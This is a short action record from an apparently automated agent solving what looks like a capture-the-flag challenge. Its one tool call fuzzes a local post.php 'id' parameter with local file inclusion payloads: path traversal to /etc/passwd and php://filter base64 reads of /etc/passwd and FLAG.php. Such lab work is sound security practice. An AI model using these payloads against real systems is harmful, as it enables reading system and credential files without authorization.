# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 post.php?id 的本地文件包含与 php://filter 读取能力","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":2500,"max-requests":5,"query":{"id":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32969/post.php","variables":{"p":["/etc/passwd","../../../../etc/passwd","php://filter/convert.base64-encode/resource=/etc/passwd","php://filter/convert.base64-encode/resource=/FLAG.php","php://filter/convert.base64-encode/resource=../../../../FLAG.php"]}},"identifier":"lfi_probe_post_id"}
```

